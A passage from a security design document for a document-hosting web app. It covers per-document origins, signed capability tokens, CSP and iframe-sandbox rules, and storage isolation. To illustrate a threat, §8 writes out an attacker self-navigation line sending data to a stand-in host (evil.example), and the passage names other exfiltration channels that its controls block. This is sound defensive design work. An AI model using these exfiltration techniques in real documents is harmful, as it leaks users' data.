  `docOriginLabel(public_id, ORIGIN_LABEL_KEY)` (§4.1). **Never rotate** — back
  up alongside disaster-recovery secrets, because changing it shifts every
  document's origin and orphans saved `localStorage`/`IndexedDB` state. If
  `CONTENT_ORIGIN` is set while `ORIGIN_LABEL_KEY` is unset or empty, fail
  closed and log.

`CONTENT_ORIGIN` carries the **base content origin** (scheme + registrable
parent domain + optional local-dev port); per-document origins are constructed
by prepending `<docOriginLabel(publicId, env.ORIGIN_LABEL_KEY)>.` to its host
(e.g., `https://slopcafe.tech` → `https://<docid>.slopcafe.tech`, and in local
dev `http://localhost:8787` → `http://<docid>.localhost:8787`). Origins are
parsed through the same strict canonicalization rules as `normalizeOrigin` in
`src/cors.ts` (scheme + host + optional port; no path, query, fragment,
userinfo, or wildcard). In addition:

- `CONTENT_ORIGIN` and `APP_ORIGIN` must be **distinct origins** — and for
  production non-loopback hosts, distinct registrable domains over `https:` (so
  `<docid>.<content-host>` can never be same-site with `APP_ORIGIN`, nor a
  subdomain of `APP_ORIGIN`). Reject IP-literal `CONTENT_ORIGIN` (cannot take a
  subdomain label; use `http://localhost:8787` in local dev, §12). If
  `CONTENT_ORIGIN` is set without a valid `APP_ORIGIN` or non-empty
  `ORIGIN_LABEL_KEY`, or violates these rules, fail closed and log (same
  discipline as `cors.bad_origin` / `HOMEPAGE_PUBLIC_ID`).
- Never allow `http:` for non-loopback `CONTENT_ORIGIN` or `APP_ORIGIN` (plain
  `http://127.0.0.1:…` / `http://localhost:…` stays permitted for `wrangler dev`).

The config **ladder** — each rung gated on the one below, so misconfiguration
fails safe:

1. **`CONTENT_ORIGIN` unset → single-domain, static-only.** Byte-serving is
   same-origin `/d/:id/raw`, shell CSP `frame-src 'self'`, raw CSP
   `frame-ancestors 'self'`, scripts off. Unchanged from today.
   `ALLOW_DOCUMENT_SCRIPTS` is **inert** here — a single-domain deploy *cannot*
   enable scripts (there is no isolated per-document origin to run them on),
   and the code must refuse to honor it.
2. **`CONTENT_ORIGIN` set (with valid, distinct `APP_ORIGIN` and non-empty
   `ORIGIN_LABEL_KEY`) → multi-origin per-document serving, static-only.** All
   browser-framed doc bytes serve from
   `https://<docid>.slopcafe.tech/d/:id/raw`; private docs and historical
   versions carry a capability token. Still static (opaque-origin, scriptless)
   unless rung 3.
3. **`ALLOW_DOCUMENT_SCRIPTS=true` (requires rung 2) → scripts eligible.**
   The served version's per-version script profile (`versions.script_profile`)
   decides which versions receive `sandbox="allow-scripts allow-same-origin"`
   and scripted `RAW_CSP` (§8–§9).

`APP_ORIGIN` is explicit (not derived from the request) because the content
branch must name it *exactly* in `frame-ancestors` (§8) and in syntactic
redirects (§4), while the content request's own `Host` is
`<docid>.slopcafe.tech`, not `slopcafe.com`.

## 6. The content-origin capability token (the private & history bridge)

This is the mechanism that makes constraint #2 (no forced-public) and operator
version-history viewing hold across the cross-site boundary. Every
`<docid>.slopcafe.tech` origin is on a different registrable domain from
`slopcafe.com`, so the operator's host-only `SameSite=Lax` `awh_session` cookie
**structurally cannot reach it** — the content origin's principal is *always
anonymous by construction*. For live public docs that is exactly right. For
**private docs** and for **operator historical-version views** (`/d/:id/v/:n/raw`,
which `src/serve.ts` gates as operator-only for *both* public and private
documents), we authorize the read without the cookie following via a
**short-lived signed capability token**.

**Minted** by the app-origin **shell** handlers (`serveShell` / `serveBySlug`
for private live docs after `canRead` passes; `serveVersionShell` for *every*
historical version — public or private — after `authenticateOperatorRequest`
passes):

```
payload = base64url(JSON{ pv: 1, s: "live" | "version", d: public_id, v: version_no, exp: nowMs + TTL })
token   = payload + "." + hmacSha256Hex(payload, capSigningKey)
```

- **Pure crypto core (`src/content-cap.ts`)** following `src/session.ts`'s exact
  discipline: reuses `hmacSha256Hex` and `timingSafeEqual` from `src/auth.ts`,
  takes explicit `nowMs` / `pepper` / `epoch`, validates the hex signature
  shape/length (`/^[0-9a-f]{64}$/`) **before** `timingSafeEqual` (bounding work
  since `timingSafeEqual` loops `max(len(a), len(b))` and HMAC-SHA256 hex
  length is public), checks the signature **before** `JSON.parse`, validates
  `pv === 1`, exact string `d` (`typeof o.d === "string" && o.d === expectedId`),
  `v` as a safe integer `>= 1` (`typeof o.v === "number" &&
  Number.isSafeInteger(o.v) && o.v >= 1`), and finite `exp > nowMs`, and
  **fails closed** (refuses to mint / returns `null` on verify) if
  `HMAC_PEPPER` is unset or empty.
- **`capSigningKey`** derives from `HMAC_PEPPER`, **not** `OPERATOR_TOKEN`:
  `hmacSha256Hex("awh-content-cap/v" + CAP_EPOCH, HMAC_PEPPER)`. `CAP_EPOCH`
  (default `"1"`) is the cheap "invalidate all outstanding caps" knob; rotating
  `HMAC_PEPPER` also invalidates them. Never log the token in application logs
  or `audit_events`. *(Note: Cloudflare Workers Logs (`[observability]`)
  automatically record request URLs including `?t=` query strings inside the
  operator's account — see §14.)*
- **TTL** short (~5 min). The iframe loads once on shell render, so a short life
  is ample; a stale token just means reloading the top-level shell on
  `slopcafe.com`, which re-mints — and lands on the **same `<docid>.slopcafe.tech`
  origin**, so any saved `localStorage`/`IndexedDB` state is preserved across
  token refreshes.
- **Triple binding (`hostLabel === expectedLabel(pathId)` and `pathId === token.d`)
  + explicit scope (`s`) + exact version (`v`).** Separating `"live"` from
  `"version"` guarantees a live-doc token cannot be replayed against
  `/d/:id/v/:n/raw` and a historical-version token cannot be replayed against
  `/d/:id/raw`; binding the host label to `pathId` and `token.d` guarantees a
  token minted for Document A can never be redeemed on Document B's origin.

**Verified** on the content branch (`<docid>.slopcafe.tech`), in strict
no-oracle order:

- **`GET /d/:id/raw` (live document):**
  1. Reject any `Service-Worker` header; validate `PUBLIC_ID_RE` and enforce
     **host-to-path binding** (`timingSafeEqual(hostLabel, docOriginLabel(id,
     env.ORIGIN_LABEL_KEY))`). Any mismatch → opaque `404` before D1.
  2. Enforce the **framed-only gate** before D1 (§4.2, §8):
     - `Sec-Fetch-Dest === "document"` → syntactic `302` redirect to
       `${APP_ORIGIN}/d/${id}` (stripping any query string including `?t=`,
       with `Referrer-Policy: no-referrer` and `Cache-Control: no-store`; zero
       D1 read, zero existence oracle).
     - `Sec-Fetch-Dest !== "iframe"` (including absent header or any other
       destination) → opaque `404`.
  3. Run the D1 lookup using `SERVED_VER_SQL` (`src/served-version.ts`, issue
     #43). Missing row or `revoked_at` set → opaque `404`. *(The token never
     bypasses this — revoke kills a leaked token instantly.)*
  4. `visibility === "public"` → serve the promoted `published_ver` bytes
     resolved by `SERVED_VER_SQL`, **no token required** (any `?t=` is ignored,
     so a token can never override the publication boundary on a public doc).
  5. `visibility === "private"` → require `?t=`. Check 64-char hex sig shape,
     constant-time-verify the HMAC, check `pv === 1`, `s === "live"`,
     `exp > now`, exact string `d === id`, and safe integer `v >= 1`, then look
     up and serve **exact** version `v` (`version_no = v` on `d` with
     `d.revoked_at IS NULL`). Any failure → the **same opaque `404`** a
     missing/private-to-anonymous doc gives. **Never `401`, no existence
     oracle.**
  6. **After** the gate passes, check `If-None-Match` (`ifNoneMatchSatisfied` in
     `src/conditional.ts`) → `304` if matched (preserving no-oracle ordering),
     then stream from R2 (prepending `READER_THEME_PREFIX` for
     `source_format === "markdown"`). Never emit `x-doc-current-version` on the
     content branch (it is a credentialed writer preflight header only).

- **`GET /d/:id/v/:n/raw` (operator historical version — public OR private):**
  1. Reject any `Service-Worker` header; validate `PUBLIC_ID_RE`, enforce
     **host-to-path binding** (`timingSafeEqual(hostLabel, docOriginLabel(id,
     env.ORIGIN_LABEL_KEY))`), and validate positive integer `n`.
  2. Enforce the **framed-only gate** before D1: `Sec-Fetch-Dest === "document"`
     → syntactic `302` redirect to `${APP_ORIGIN}/d/${id}/v/${n}` (stripping
     any `?t=`, zero existence oracle); `Sec-Fetch-Dest !== "iframe"` → opaque
     `404`.
  3. Require `?t=`. Check 64-char hex sig shape, verify HMAC, `pv === 1`,
     `s === "version"`, `exp > now`, exact string `d === id`, and safe integer
     `v === n`. Any failure → opaque `404`. *(Always required — even when
     `doc.visibility === "public"` — because historical and unpromoted versions
     of public documents are operator-only under issue #43.)*
  4. D1 lookup for `(public_id, version_no = n)` with `d.revoked_at IS NULL`.
     Missing or revoked → opaque `404`.
  5. `If-None-Match` → `304` check, then stream from R2 (with Markdown theme
     prefix if `source_format === "markdown"`).

**Framed-only delivery & `?t=` lifecycle:**
Because **all** documents render strictly framed inside the `slopcafe.com`
viewer (Round 5 decision), `?t=` tokens live only in the iframe `src` attribute
and never sit in a top-level browser address bar or top-level browser history.
If a user ever copies an iframe URL and visits it directly at top level,
`Sec-Fetch-Dest: document` redirects cleanly to `https://slopcafe.com/d/:id`
(or `/d/:id/v/:n`) **without forwarding `?t=`**, where the viewer re-checks
their `awh_session` cookie (or prompts Sign in) and transparently re-mints `?t=`
onto the same `<docid>.slopcafe.tech` origin.

What the token does **not** grant: no write, no operator authority, no
cross-document access, no bypass of existence/`revoked_at`, and no bypass of
`published_ver` on public docs. It is strictly a time-boxed read capability for
one doc-version's bytes on that document's own origin.

## 7. Render flow, end to end

Multi-origin mode, operator viewing a **private** scripted doc (e.g., a game
damage calculator):

1. Browser → `GET https://slopcafe.com/d/:id` (top-level shell, app origin).
   Operator's `awh_session` cookie present → `authenticateOperatorRequest` →
   operator.
2. `canRead(operator, doc)` → true. Shell handler computes the document's stable
   origin `https://<docid>.slopcafe.tech` (`docOriginLabel(public_id,
   env.ORIGIN_LABEL_KEY)`) and mints a `"live"` capability token (§6) because
   `doc.visibility === "private"`, pinned to `servedVersion(row)`.
3. Shell HTML returned with
   `<iframe sandbox="allow-scripts allow-same-origin" src="https://<docid>.slopcafe.tech/d/:id/raw?t=<token>" referrerpolicy="no-referrer">`,
   `SHELL_CSP` allowing **exact** `frame-src https://<docid>.slopcafe.tech`
   (§8), `Cross-Origin-Opener-Policy: same-origin`, and a visible "Scripted
   document" marker in the shell chrome. Sandbox flags are derived from the
   **served version's** script profile (`allow-scripts allow-same-origin` when
   rung 3 is on and that version's profile is scripted; static `SANDBOX`
   otherwise — §9).
4. Browser loads the iframe → `GET https://<docid>.slopcafe.tech/d/:id/raw?t=…`
   with `Sec-Fetch-Dest: iframe` (per-document content origin; **no app cookie**
   flows here). `withContentOrigin` matches the strict `<26-char-label>.slopcafe.tech`
   pattern and dispatches to `contentHandler` (bypassing OAuth/CORS). Handler
   checks `timingSafeEqual(hostLabel, docOriginLabel(id, env.ORIGIN_LABEL_KEY))`
   and `Sec-Fetch-Dest === "iframe"`, verifies revoke + token (§6), reads the
   served version's script profile, and serves the bytes with
   `frame-ancestors https://slopcafe.com`, `COMMON_HEADERS`, and the matching
   `RAW_CSP` including the defense-in-depth HTTP CSP `sandbox` directive
   (`sandbox allow-scripts allow-same-origin` for scripted; `sandbox
   allow-popups allow-popups-to-escape-sandbox` for static).
5. The scripted version runs in its **own unique origin**
   `https://<docid>.slopcafe.tech` (enforced by both the iframe `sandbox`
   attribute and the HTTP CSP `sandbox` header): it can save and read state in
   its own `localStorage` and `IndexedDB`, has **no** app cookies, **no** app
   DOM access (cannot touch `window.parent` / `window.frameElement`), **no**
   other document's storage or DOM, **no** `fetch`/XHR/`WebSocket` under
   `connect-src 'none'` (plus `webrtc 'block'` where supported), and **no**
   popups, modals, or form submissions in v1.
6. On a **static** version rendered from `https://<docid>.slopcafe.tech`, if the
   user clicks a cross-document link `<a href="/s/other-doc">` (or
   `/d/<other>/manage`, `/d/<other>/v/<n>`, `/docs/…`, tagged `target="_blank"
   rel="noopener noreferrer"` by sanitizer v1.6/v1.7), the new tab hits
   `https://<docid>.slopcafe.tech/s/other-doc`, receives a syntactic `302` to
   `https://slopcafe.com/s/other-doc`, and opens normally on the app origin.
   (On a **scripted** version in v1, `allow-popups` is off by design; see §9.)

The other three app-origin shells behave symmetrically:

- **Public `/d/:id` and `/s/:slug`:** identical minus step 2's mint and `?t=`
  (tokenless `https://<docid>.slopcafe.tech/d/:id/raw`, serving `published_ver`,
  with exact `frame-src https://<docid>.slopcafe.tech`).
- **Homepage `/` (`serveHomepage`, `HOMEPAGE_PUBLIC_ID`):** always public,
  embeds tokenless `https://<homepageDocId>.slopcafe.tech/d/${homepageId}/raw`
  with exact `frame-src https://<homepageDocId>.slopcafe.tech`.
- **Historical version `/d/:id/v/:n` (`serveVersionShell`):** operator-only;
  always mints a `"version"` token (for both public and private docs) and embeds
  `https://<docid>.slopcafe.tech/d/:id/v/:n/raw?t=<token>`. For scripted
  versions, `/d/:id/v/:n` omits `allow-same-origin` by default (`sandbox="allow-scripts"`)
  so unpromoted drafts cannot mutate the operator's live saved storage (§10.1).

Single-domain mode collapses all four shells back to today's same-origin `/raw`.

## 8. The two-sided CSP handshake, framed-only gate & defense-in-depth CSP `sandbox`

Cross-origin embedding requires *both* origins to opt in, so two CSP builders
in `src/serve-policy.ts` move together in multi-origin mode (staying
byte-identical to today's static strings when `CONTENT_ORIGIN` is unset):

- **Shell page (app origin, `SHELL_CSP`):**
  Today's verbatim policy is:
  ```
  default-src 'none'; script-src 'self'; style-src 'unsafe-inline';
  frame-src 'self'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'
  ```
  In multi-origin mode, because every shell handler already knows the exact
  `public_id` before sending headers, `frame-src 'self'` becomes the **exact**
  per-document origin **`frame-src https://<docid>.slopcafe.tech`** (strictly
  tighter than wildcard `frame-src https://*.slopcafe.tech`: a shell can only
  ever frame its own document's origin). **Load-bearing security role:**
  `sandbox` never stops a browsing context from navigating *itself* (`location
  = "https://evil.example/?d=…"`), and CSP `navigate-to` was removed from W3C
  CSP3 with zero browser support. Because all documents render strictly inside
  the viewer (Round 5 decision), `SHELL_CSP`'s exact `frame-src` is the
  **load-bearing wall** that blocks every framed scripted document (public and
  private alike) from navigating to any off-origin URL — closing
  self-navigation exfiltration and phishing across the board. `script-src 'self'`
  (for `/shell.js`, which has **no** `message` event listener — pinned as a
  regression invariant) and every other directive stay untouched.
- **Content `/raw` (per-document origin, `RAW_CSP`):**
  Today's verbatim static policy is:
  ```
  default-src 'none'; img-src 'self' data:; style-src 'unsafe-inline' data:;
  font-src 'self' data:; frame-ancestors 'self'; base-uri 'none'; form-action 'none'
  ```
  In multi-origin mode, `frame-ancestors 'self'` becomes
  `frame-ancestors https://slopcafe.com` (built from `APP_ORIGIN`, exact, no
  wildcard), paired with the server-side `Sec-Fetch-Dest: iframe` gate (§4.2)
  **and a defense-in-depth HTTP CSP `sandbox` directive** matching the iframe's
  flags:
  - **Static versions on `<docid>.slopcafe.tech`:** emit
    `sandbox allow-popups allow-popups-to-escape-sandbox` (no `allow-scripts`,
    no `allow-same-origin`), matching the shell's static iframe `SANDBOX` so
    clicked `target="_blank"` links open tabs while forcing an opaque origin
    (`null`) with zero script execution.
  - **Scripted versions on `<docid>.slopcafe.tech`:** emit
    **`sandbox allow-scripts allow-same-origin`** on live `/d/:id/raw` (no
    `allow-popups*`, no `allow-modals`, no `allow-forms`, no
    `allow-top-navigation*`, no `allow-downloads`), and opaque **`sandbox
    allow-scripts`** (without `allow-same-origin`) by default on draft/historical
    previews `/d/:id/v/:n/raw` (§10.1).
  - **App-origin Bearer `/raw`, `/d/:id`, and `/s/:slug` in multi-origin mode:**
    keep static `RAW_CSP` (never adding `script-src`) **and add bare `sandbox`**
    (opaque origin, zero flags) as defense in depth in case a scripted doc's `H`
    fetched over Bearer is ever rendered directly in a browser or webview (§11.2).
- **What framed-only simplifies — and what stays as defense in depth (and why):**
  1. **What framed-only simplifies:** Making **all** documents framed-only
     (no standalone mode, no "Open standalone" chrome link) eliminates the
     private-vs-public framing split and closes top-level self-navigation
     exfiltration/phishing for both public and private documents — because
     `Sec-Fetch-Dest: document` redirects to `https://slopcafe.com/d/:id` (or
     `/d/:id/v/:n`) before D1 and every rendered document is governed by
     `SHELL_CSP`'s exact `frame-src https://<docid>.slopcafe.tech`.
  2. **Why BOTH `Sec-Fetch-Dest: iframe` AND `frame-ancestors https://slopcafe.com`
     are load-bearing together:** `Sec-Fetch-Dest` is a browser-enforced
     Fetch Metadata forbidden header (supported in Chrome 76+, Firefox 90+,
     Safari 16.4+; page JS cannot spoof it) that blocks top-level and
     non-iframe loads (`document` redirects to the viewer; absent or any other
     value fails closed with `404`). However, `Sec-Fetch-Dest: iframe` proves
     only that a request is an iframe load, **not who is framing it** — a rogue
     third-party page embedding `<iframe src="https://<docid>.slopcafe.tech/d/:id/raw">`
     still triggers `Sec-Fetch-Dest: iframe`. `frame-ancestors https://slopcafe.com`
     is what guarantees only Slopcafe's own viewer (carrying exact `frame-src`
     and no `message` listener) may render the frame. *(Note: `Sec-Fetch-Dest`
     is a browser-navigation wall, not an auth check — private docs are still
     gated by `?t=` + D1 existence/revocation.)*
  3. **Why HTTP CSP `sandbox` is STILL kept as defense in depth (and must match
     the iframe attribute):** Even though top-level standalone browsing is no
     longer a supported mode, keeping the matching HTTP CSP `sandbox` directive
     on content-origin `/raw` responses remains valuable defense in depth for
     two concrete reasons:
     - *Shell/header drift & stale-shell fail-safe:* A document's effective
       sandbox is the *intersection of permissions* across `<iframe sandbox="…">`
       and HTTP `Content-Security-Policy: sandbox …`. Emitting HTTP CSP
       `sandbox` means the byte surface self-enforces its own sandbox even if a
       future shell bug drops or loosens `<iframe sandbox>`, and a stale shell
       framing a version whose profile changed fails safe to the stricter
       intersection (conversely, live scripted responses must keep
       `allow-same-origin` in HTTP CSP `sandbox` so the intersection does not
       strip it and break `localStorage`/`IndexedDB`).
     - *Non-standard client / edge fallback:* If a content response were ever
       rendered outside the shell (e.g., an unusual client, WebView, or proxy
       quirk), HTTP CSP `sandbox` still enforces opaque origin on static docs
       and blocks popups, modals, forms, and downloads on scripted docs.
- **Scripted `RAW_CSP` directives (derived from the served version's profile):**
  Under `default-src 'none'` with no `script-src`, browsers block all script
  execution even when `allow-scripts` is set. For **scripted versions only**
  (when rung 3 is on and the served version's profile is scripted), `RAW_CSP`:
  - adds `script-src` matching Kyle's decision on inline/module/eval scripts
    (the baseline self-contained choice is `script-src 'unsafe-inline'`, keeping
    external script hosts blocked; **never** add `'self'` to a scripted
    `script-src`, and keep `'unsafe-eval'` / `wasm-unsafe-eval` / external CDNs
    off unless explicitly chosen);
  - **explicitly emits `worker-src 'none'; child-src 'none'; frame-src 'none';
    object-src 'none'; manifest-src 'none'`** (emitted on *all* content `/raw`
    responses, static and scripted). **Why explicit denial is mandatory:** per
    W3C CSP3, `worker-src` falls back to `child-src`, then **`script-src`**,
    then `default-src`. Without explicit `worker-src 'none'` and `child-src
    'none'`, setting `script-src` silently hands worker governance to
    `script-src` — not `default-src` — so adding `'self'`, `blob:`, or a CDN
    under open decision #1 would silently allow Web Workers and Service Workers
    (and a registered Service Worker on `<docid>.slopcafe.tech` would outlive
    revoke and intercept every future `?t=` token!). Belt-and-suspenders at the
    HTTP layer: content hosts **never** serve a JavaScript MIME type
    (`text/html; charset=utf-8` + `nosniff` only) and return opaque `404` for
    any request carrying a `Service-Worker` header (§4.2);
  - adds explicit `connect-src 'none'` (blocking `fetch()`, `XMLHttpRequest`,
    `WebSocket`, `EventSource`, and `navigator.sendBeacon()` — **not** total
    exfiltration; see §14 for residual channels) — or Kyle's chosen network
    policy;
  - adds `webrtc 'block'` where supported (blocking WebRTC ICE/STUN/DNS
    exfiltration in supporting engines; residual risk on non-supporting engines
    is tracked in §14);
  - **drops `'self'` from `img-src` and `font-src`** (`img-src data:; font-src
    data:`) so scripted versions cannot issue subresource requests back to
    `<docid>.slopcafe.tech`;
  - sets defense-in-depth `sandbox allow-scripts allow-same-origin` on live
    scripted `/raw` (no `allow-popups*` in v1) and `sandbox allow-scripts` (no
    `allow-same-origin`) by default on `/d/:id/v/:n/raw`.
  Static versions **never** receive `script-src` or `allow-same-origin` even in
  multi-origin mode.
- **Additional hardening headers on every content `/raw` response (kept for
  framed defense in depth):**
  Alongside `COMMON_HEADERS` (`Cache-Control: no-store`, `Referrer-Policy:
  no-referrer`, `X-Content-Type-Options: nosniff`, `X-Robots-Tag: noindex`),
  every content-origin `/raw` response emits:
  - `Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=(), bluetooth=(), display-capture=(), publickey-credentials-get=(), browsing-topics=()`
    (deny-all — prevents a framed scripted doc from prompting for camera,
    microphone, geolocation, or hardware APIs);
  - `Origin-Agent-Cluster: ?1` (hints process/agent-cluster isolation per
    `<docid>.slopcafe.tech` origin rather than sharing across `*.slopcafe.tech`);
  - `Cross-Origin-Resource-Policy: same-origin` (blocks cross-origin subresource
    embedding of `/raw` responses);
  - `X-DNS-Prefetch-Control: off` (belt-and-suspenders against `<link
    rel="dns-prefetch">` DNS exfiltration, §14).
- **App-origin HTML `Cross-Origin-Opener-Policy`:**
  Send `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML pages
  (`/login`, `/authorize`, `/admin/console/*`, `/d/:id/manage`, and the
  document shells) as defense-in-depth isolating browsing context groups from
  any cross-origin window.
- **Subresource `'self'` note:** on static versions, `img-src 'self' data:` and
  `font-src 'self' data:` already carry `data:` (and `style-src 'unsafe-inline'
  data:` supports `<style>` blocks since sanitizer v1.4,
  [`style-support-design.md`](style-support-design.md)). On scripted versions,
  `'self'` is dropped (`img-src data:; font-src data:`). If the proposed curated
  font library ([`font-support-design.md`](font-support-design.md)) later ships
  `/fonts/*`, those static font routes would either also be exposed on the
  content origins (or a dedicated static origin) and explicitly allowlisted in
  `font-src`.

`COMMON_HEADERS` (`Cache-Control: no-store`, `Referrer-Policy: no-referrer`,
`X-Content-Type-Options: nosniff`, `X-Robots-Tag: noindex`) remain on every
`/raw` response so `?t=` tokens never leak via `Referer` and revocations take
effect immediately. In single-domain mode both framing directives collapse back
to `'self'` and nothing changes.

## 9. The JS-support gate (sandbox flags & per-version profile)

Today's static `SANDBOX` (`src/serve-policy.ts`) is:

```ts
export const SANDBOX = "allow-popups allow-popups-to-escape-sandbox";
```

Static versions keep this exact sandbox even on `<docid>.slopcafe.tech`: no
`allow-scripts`, no `allow-same-origin`, no `allow-top-navigation*`.

When scripts are enabled for a served version (rung 3 on, served version's
`script_profile === "scripted"`):

- **Use `sandbox="allow-scripts allow-same-origin"` — enforced in BOTH the
  iframe attribute AND the response HTTP CSP `sandbox` directive.**
  **Why combining `allow-scripts` + `allow-same-origin` is safe here (and ONLY
  here):**
  Standard browser security advice warns *"never combine `allow-scripts` and
  `allow-same-origin` — the embedded document can remove its own `sandbox`
  attribute."* That warning is specifically about **same-origin embedding**
  (where the iframe and its parent shell share an origin): removing the
  `sandbox` attribute on the `<iframe>` DOM element requires reaching
  `window.frameElement` or `window.parent.document`, which the browser's
  Same-Origin Policy allows **only** when iframe and parent are same-origin.
  Under Slopcafe's per-document origin architecture, **three invariants hold
  simultaneously**:
  1. **Cross-site from the embedder (`slopcafe.com`):** The iframe origin is
     `https://<docid>.slopcafe.tech` and the parent shell is
     `https://slopcafe.com`. Because they are cross-origin (and distinct
     registrable domains), `window.frameElement` returns `null` and
     `window.parent.document` throws `SecurityError`. The scripted document
     **cannot** access the shell DOM or strip its own `sandbox` attribute.
  2. **Unique to this single document:** `<docid>` is a keyed one-way HMAC
     label (`docOriginLabel`, 128 bits) of this document's `public_id`, and
     `withContentOrigin` + `contentHandler` refuse to serve any other document
     on this host (`timingSafeEqual(hostLabel, docOriginLabel(id,
     ORIGIN_LABEL_KEY))`). No other document shares its origin, DOM,
     `localStorage`, or `IndexedDB`.
  3. **Holds zero app credentials:** `awh_session` and `awh_csrf` are host-only
     cookies on `slopcafe.com` and structurally cannot cross to
     `*.slopcafe.tech`. There are no ambient operator or agent credentials on
     the document's origin.
  *Corollary:* **`allow-scripts allow-same-origin` must NEVER be emitted in
  single-domain mode** (where the iframe would be same-origin with
  `slopcafe.com` — the config ladder in §5 makes rung 3 impossible without
  `CONTENT_ORIGIN` set and verified distinct from `APP_ORIGIN`).
- **Still NO popups in v1 (and no modals, forms, or top-navigation):**
  `src/serve-policy.ts` justifies `allow-popups allow-popups-to-escape-sandbox`
  on static frames on the ground that *"no `allow-scripts` ⇒ no programmatic
  `window.open`; the ONLY way to spawn a popup is a real user click on an
  anchor."* That justification breaks the moment `allow-scripts` turns on:
  `rel="noopener noreferrer"` is injected by the sanitizer on `<a>` anchors
  **only** (`sanitizer/src/lib.rs`), **not** on a script's `window.open()`.
  Under `allow-scripts allow-popups allow-popups-to-escape-sandbox`, a script's
  `window.open()` retains a `WindowProxy` handle to the unsandboxed popup and
  can re-navigate it later, or exfiltrate typed `<input>` values in a popup URL
  on the next click. Therefore, in v1, scripted frames get
  **`sandbox="allow-scripts allow-same-origin"` only** — omitting:
  - `allow-popups` and `allow-popups-to-escape-sandbox` (no `window.open()` or
    popup tabs),
  - `allow-top-navigation` / `allow-top-navigation-by-user-activation` (cannot
    hijack the `slopcafe.com` shell),
  - `allow-modals` (no `alert`/`confirm`/`prompt` DoS),
  - `allow-forms` (blocks HTML `<form>` submission navigation, belt-and-suspenders
    with `form-action 'none'` — **note:** client-side interactive tools like a
    damage calculator using `<input>`, `<select>`, `<textarea>`, `<button>`, and
    `addEventListener` do **not** need `allow-forms`),
  - `allow-downloads`, `allow-pointer-lock`, `allow-orientation-lock`,
    `allow-presentation`.
  Paired with a visible **"Scripted document" marker** in the shell chrome
  (`src/serve-shell.ts`) and `Cross-Origin-Opener-Policy: same-origin` on
  app-origin HTML (`/login`, `/authorize`, `/admin/console/*`, `/d/:id/manage`,
  shells).
  **UX consequence (open decision #2):** Because scripted frames omit `allow-popups`
  *and* `SHELL_CSP`'s exact `frame-src https://<docid>.slopcafe.tech` blocks
  in-frame navigation to any other origin (including `/s/*` redirects back to
  `slopcafe.com`), **scripted documents have no working clickable links at all
  in v1** (neither outbound links nor cross-document links). Self-contained
  interactive tools can display copyable text/URLs instead.
- **Per-version script profile (recommended over per-document).** Because `H`
  is sanitized at **write time per version** (`src/document-write.ts`), storing
  a mutable `documents.allow_scripts` boolean breaks down: flipping the flag
  after a write does nothing useful (stored `H` was already stripped off→on, or
  remains script-bearing on→off), `published_ver` and `current_ver` can differ
  in profile, and both `POST /admin/restore` (`src/backup.ts`) and the
  identical-write no-op collapse (`updateDocumentCore`) key on the write-time
  sanitize step. Instead:
  - Record the profile on **`versions`** (e.g., `versions.script_profile TEXT
    NOT NULL DEFAULT 'static' CHECK (script_profile IN ('static', 'scripted'))`,
    paralleling `versions.source_format` from migration `0003`).
  - Derive the iframe `sandbox` attribute and `RAW_CSP` (both in the shells and
    on `/raw` + `/v/:n/raw`) from the **served version's** profile
    (`v.script_profile` via `SERVED_VER_SQL` for live renders, and `version_no
    = ?` for `/v/:n`). Least privilege: static versions keep static `SANDBOX`
    and scriptless `RAW_CSP` even on `<docid>.slopcafe.tech` when rung 3 is on,
    and a historical or promoted static version stays static even if a newer
    draft is scripted.
  - Treat changing a document's profile as a **content write** (minting a new
    version re-sanitized from source `S` through the target profile).
  - Include `script_profile` in `updateDocumentCore`'s **identical-write no-op
    collapse key** (alongside `source_sha256`, `sanitizer_v`, `source_format`,
    title, description, tags, slug), so re-pushing identical source `S` under a
    different profile writes a new version rather than collapsing.
  - Who may select the scripted profile (standing requirement: **operator-only**
    while `slopcafe.tech` is off the PSL, like `visibility`/`promote`; still
    under discussion for a later round) is tracked under open decision #3.
- **Authoring/sanitizer layer (issue #3):** widening the Rust/WASM sanitizer
  allowlist for scripted versions — `<script>`, interactive elements like
  `<button>`/`<input>`/`<select>`/`<textarea>`/`<canvas>`/`<dialog>`, while
  keeping `on*=` attributes stripped (recommended) — must be a separate profile
  (`sanitize_scripted`) with its **own** version stamp (e.g.,
  `ammonia-scripted-v1.0` stored in `versions.sanitizer_v`) rather than bumping
  the static `sanitizer_version()` (`ammonia-v1.8`). Keeping static `sanitize()`
  and static `sanitizer_version()` unchanged avoids triggering one spurious new
  version on every existing static document's next identical re-push.

## 10. Storage scope, browser partitioning & Safari UX

This section spells out how `localStorage` and `IndexedDB` behave on
`https://<docid>.slopcafe.tech`, because modern browsers treat third-party
iframe storage differently from first-party top-level storage — and Safari in
particular has eviction rules that shape user expectations.

### 10.1 Per-origin isolation & behavior across versions

- **Per-document storage jar:** `localStorage`, `IndexedDB`, `sessionStorage`,
  and the Cache API are scoped strictly by browser origin
  `(scheme, host, port)` = `https://<docid>.slopcafe.tech`. Document A and
  Document B cannot read, enumerate, or overwrite each other's storage.
  (Service Workers and Web Workers are blocked explicitly by `worker-src 'none';
  child-src 'none'` plus MIME-type / `Service-Worker` header rejection, §8.)
- **Shared across versions of the same document:** Because the origin derives
  from the document's **stable `public_id`** — never from `version_no` — all
  versions of the same document (v1, v2, v3, …) share the exact same origin and
  therefore the same `localStorage` and `IndexedDB`.
  - **Benefit:** When an agent or operator publishes v2 of a game damage
    calculator (fixing a formula or adding an item), the user's saved loadout in
    `localStorage` survives the update seamlessly.
  - **Authoring discipline (`try/catch` around storage access, not only
    `JSON.parse`):** Chrome profiles with third-party cookies blocked (and
    strict privacy modes in Firefox/other browsers; Chrome Incognito behavior
    must be verified on staging) throw **`SecurityError`** on `window.localStorage`
    / `indexedDB.open()` access itself inside a cross-site iframe. Authoring
    guidance (`skills/publishing.md` in PR 5) must wrap **every storage read and
    write** (`try { window.localStorage.getItem(…) } catch { … }`) with an
    in-memory fallback — not only `JSON.parse` — alongside a schema version key
    and defaults for newly added fields.
  - **Draft & historical previews (`/d/:id/v/:n`) — opaque by default:**
    Rendering an unpromoted draft at `/d/:id/v/:n` with `allow-same-origin`
    would let a buggy draft read or corrupt the live published version's
    `localStorage`/`IndexedDB` in the operator's browser. Therefore, **`/d/:id/v/:n`
    omits `allow-same-origin` by default** (`sandbox="allow-scripts"` only on
    scripted `/v/:n`, forcing an opaque origin `null` so draft previews are
    isolated from live state).
